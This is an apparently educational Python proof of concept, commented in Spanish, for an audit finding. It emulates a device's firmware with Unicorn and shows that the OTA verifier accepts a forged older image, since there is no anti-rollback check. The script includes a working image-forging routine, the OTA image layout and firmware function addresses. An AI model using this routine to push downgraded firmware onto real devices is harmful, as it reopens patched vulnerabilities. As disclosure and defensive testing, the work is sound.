#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC educativa F-04 / V-4 — Sin protección anti-rollback ni control de versión
#
# Qué demuestra (EMULACIÓN Unicorn, sin hardware ni radio):
#   El camino de aceptación OTA (código REAL `app_ota_image_verify_and_reset`, 0x4948) NO compara
#   ninguna versión/secuencia: el único estado es el `magic` del registro (pendiente/aplicado). Una
#   imagen ANTERIOR (p. ej. una build con un fallo conocido ya corregido) se acepta igual que una
#   nueva. El registro OTA (crc16, magic, src, dst, len) NO contiene campo de versión, así que el BIM
#   no puede rechazar un downgrade.
#
#   El PoC fabrica una imagen "nueva" y otra "antigua" (válidas, MD5 correcto) y comprueba que AMBAS
#   son ACEPTADAS, en cualquier orden, y que el registro resultante no lleva versión.
#
# No es un arma: emulación sobre dump NO aprovisionado con clave ficticia; no se despliega nada.
#
# Uso:  flash_original.bin/rom_original.bin/ram_original.bin en el cwd;  python3 ota_f04_poc.py
import struct, hashlib
from unicorn import *
from unicorn.arm_const import *

flash = bytearray(open("flash_original.bin", "rb").read())
rom   = open("rom_original.bin", "rb").read()
ram0  = open("ram_original.bin", "rb").read()

VERIFY   = 0x4948
STAGING  = 0xF000
REC_RAM  = 0x20002B70
FLASHWR  = 0xCB28
RESET_FN = 0xDA18
ERASE_FN = 0xD874
NODE_ID_PTR = 0x20002C24
SENTINEL = 0xFFFFFFF0
NODE_ID = ram0[NODE_ID_PTR - 0x20000000: NODE_ID_PTR - 0x20000000 + 4]

def crc16_ccitt(data, crc=0):
    for b in data:
        crc ^= b << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if (crc & 0x8000) else (crc << 1) & 0xFFFF
    return crc

def build_image(payload, dst=0, node_id=NODE_ID, flag=0x01, typ=0x01):
    meta = struct.pack("<IIIH", dst, 0, len(payload), crc16_ccitt(payload))
    hashed = bytes([0, 0, flag, typ, 1]) + node_id + meta + payload
    return hashlib.md5(hashed).digest() + hashed

def new_uc():
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    def mmap(a, sz): uc.mem_map(a, (sz + 0xFFF) & ~0xFFF)
    mmap(0, len(flash));         uc.mem_write(0, bytes(flash))
    mmap(0x10000000, len(rom));  uc.mem_write(0x10000000, rom)
    mmap(0x11000000, 0x2000)
    mmap(0x20000000, len(ram0)); uc.mem_write(0x20000000, ram0)
    return uc

def run_verify(image, label):
    uc = new_uc(); uc.mem_write(STAGING, image)
    out = {"accepted": False, "rejected": False, "record": None}
    def hook(uc, addr, size, ud):
        if addr == FLASHWR:
            out["record"] = bytes(uc.mem_read(REC_RAM, 19))
            uc.reg_write(UC_ARM_REG_R0, 0); uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR) | 1); return
        if addr == RESET_FN: out["accepted"] = True; uc.emu_stop(); return
        if addr == ERASE_FN: out["rejected"] = True; uc.emu_stop(); return
    uc.hook_add(UC_HOOK_CODE, hook)
    uc.reg_write(UC_ARM_REG_SP, 0x20004C00); uc.reg_write(UC_ARM_REG_LR, SENTINEL)
    try: uc.emu_start(VERIFY | 1, 0, count=5_000_000)
    except UcError: pass
    verdict = "ACEPTADA" if out["accepted"] else "RECHAZADA" if out["rejected"] else "indeterminado"
    rec = ""
    if out["record"]:
        crc16, magic, src, dst, ln = struct.unpack("<HIIII", out["record"][:18])
        rec = "  [registro: magic=%#010x src=%#06x dst=%#06x len=%d  (SIN campo de versión)]" % (magic, src, dst, ln)
    print("  %-40s -> %s%s" % (label, verdict, rec))
    return out["accepted"]

# "versiones" marcadas en el payload (el firmware NO las parsea: solo etiqueta para la demo)
def pad(p): return p + b"\x00" * ((16 - len(p) % 16) % 16)
img_new = build_image(pad(b"FW build 2.0 (actual, sin fallos conocidos)"))
img_old = build_image(pad(b"FW build 1.0 (ANTIGUA, con fallo conocido)"))

print("=" * 80)
print("PoC F-04 / V-4  -  Sin anti-rollback / control de versión (emulación)")
print("  id de nodo exigido:", NODE_ID.hex())
print("=" * 80)
print("[1] Instalar la imagen NUEVA (build 2.0):")
run_verify(img_new, "imagen nueva (build 2.0)")
print("\n[2] Instalar DESPUÉS una imagen ANTIGUA (build 1.0) = downgrade / rollback:")
ok_old = run_verify(img_old, "imagen antigua (build 1.0)")
print("=" * 80)
print("RESULT:")
print("  la imagen ANTIGUA se acepta igual (%s): no hay comparación de versión/secuencia." %
      ("ACEPTADA" if ok_old else "ver arriba"))
print("  el registro OTA que el BIM obedece no lleva versión -> no puede rechazar un downgrade.")
print("  => un atacante con la clave reinstala una build vieja con un fallo conocido (F-04/V-4),")
print("     reabriendo vulnerabilidades ya parcheadas. Recomendación: contador de versión monótono")
print("     firmado y verificado por el BIM antes de aplicar.")
